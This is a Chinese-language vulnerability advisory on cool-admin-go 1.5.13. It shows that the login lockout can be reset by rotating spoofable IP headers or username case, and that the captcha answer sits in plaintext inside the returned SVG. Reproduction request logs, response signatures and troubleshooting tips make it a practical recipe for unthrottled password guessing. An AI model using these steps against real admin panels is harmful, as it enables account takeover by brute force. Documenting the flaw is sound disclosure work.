# cool-admin-go 管理口：登录失败锁定按（原始用户名 + 客户端 IP）分桶，且 IP 来自可伪造请求头

组件：cool-admin-go 1.5.13（GoFrame）
- 登录：`POST /admin/base/open/login`（JSON）
- 验证码：`GET /admin/base/open/captcha` → `data.captchaId` + `data.data`（SVG base64）

## 0. 前置
- 零账号 / 零 Cookie / 零 Token
- 必须能自定义请求头（curl / Burp / 脚本）；浏览器内无法投递
- 直连源站：`curl -s --noproxy '*'`；串行 ≥3.4s
- 验证码无需 OCR：SVG 的 `<text>` 节点明文写着答案

## 1. 源码依据（离线比对 1.5.13 落盘源码）
`modules/base/service/base_sys_login.go:37-80`
```go
failKey   := "admin:loginFail:" + username + ":" + g.RequestFromCtx(ctx).GetClientIp()
failCount >= 5  →  "登录失败次数过多,请10分钟后再试~"
// 密码错：cool.CacheManager.Set(ctx, failKey, failCount.Int()+1, 600*time.Second)
```
两个要点：
1. `username` 是**原始字符串**，不是规范化后的账号；
2. `GetClientIp()` 采信 `X-Forwarded-For` / `X-Real-IP` 等客户端头。
而 `base_sys_user.username` 的排序规则是 `utf8mb4_unicode_ci`（种子 SQL `cool-20240107-123947.sql`），`Admin`/`ADMIN`/`admin` 命中**同一行**账号记录 —— 于是同一账号可以拿到 N 份独立额度。

## 2. 复现（六发坐实 + 两发绕过）
```
# A1 固定 X-Forwarded-For: 9.9.9.9，同一不存在用户名连打 6 发（每次换 captchaId/verifyCode）
#1 → 200 | 51B | md5 3a707e0001   {"code":1001,"message":"账户或密码不正确~"}
#2 → 200 | 51B | md5 3a707e0001
#3 → 200 | 51B | md5 3a707e0001
#4 → 200 | 51B | md5 3a707e0001
#5 → 200 | 51B | md5 3a707e0001
#6 → 200 | 72B | md5 b443932b4a   {"code":1001,"message":"登录失败次数过多,请10分钟后再试~"}   ← 阈值坐实

# A2 同账号，仅把 X-Forwarded-For 改成 8.8.8.8 → 200 | 51B | md5 3a707e0001（锁被丢弃）
# A3 同账号，仅带 X-Real-IP: 7.7.7.7      → 200 | 51B | md5 3a707e0001
# A4 同账号，完全不带 IP 头              → 200 | 51B | md5 3a707e0001（第三个独立桶）
# B  已存在账号 admin + 四种不同 IP 头    → 4/4 全部 51B，无一进入 72B
```

## 3. 判据速查
| 响应 | 含义 |
|---|---|
| 200 / 51B / `md5 3a707e0001` | 命中一个**未锁**的桶（用户名或 IP 头刚换过） |
| 200 / 72B / `md5 b443932b4a` | 当前 (username, 客户端IP) 桶已锁 600s |
| 200 / 72B 换头仍是 72B | 证伪：IP 头未进分桶键 ⇒ 本条打法不成立 |
| 404 / 非 JSON / 无 captchaId | 不是 cool-admin 管理口，先换指纹 |

## 4. 验证码明文（同批佐证，零 OCR 成本）
```
GET /admin/base/open/captcha HTTP/1.1
Host: <IP>:<PORT>

HTTP/1.1 200 OK
Content-Type: application/json

{"code":1000,"message":"BaseResMessage","data":{
  "captchaId":"vy8zny01000dmu4u2p18haf5x0vl2zrv",
  "data":"data:image/svg+xml;base64,PHN2ZyB3aWR0aD0iMTUwIiBoZWlnaHQ9IjUwIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjx0ZXh0IHg9Ijc1IiB5PSIyNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNSIgZmlsbD0iI2ZmZiI+ODAxOTwvdGV4dD48L3N2Zz4="}}
```
base64 解码后 `<text ...>8019</text>` ⇒ 答案 8019 直读，可程序化复用。

## 5. 影响与定级
- 单用户名可投组数 = 用户名变体数 × 任意多个 IP 头 ⇒ 5 次/10 分钟的约束完全归零；该口退化为无频控口令 oracle。
- **不主张账号存在性 oracle**：不存在用户名同样会锁（历史那条「72B = 账号存在」的结论已被证伪）。
- medium 而非 high：绕过依赖客户端自设请求头（真实浏览器不满足），且本轮未凭此取得任何凭据 —— 属防护失效，不是身份绕过本身。

## 6. 常见失败原因
- 不带 `Content-Type: application/json` → 框架报参数错误，拿不到 51B/72B 信封。
- 复用同一个 `captchaId`/`verifyCode` → 验证码一次性，后续请求失败。
- 走平台 mitm 代理 → 出口 IP 与源头被改写，分桶结论失真（务必 `--noproxy '*'`）。
- 间隔过短 → 目标侧另有边缘频控，可能拿到非预期的 429/空体。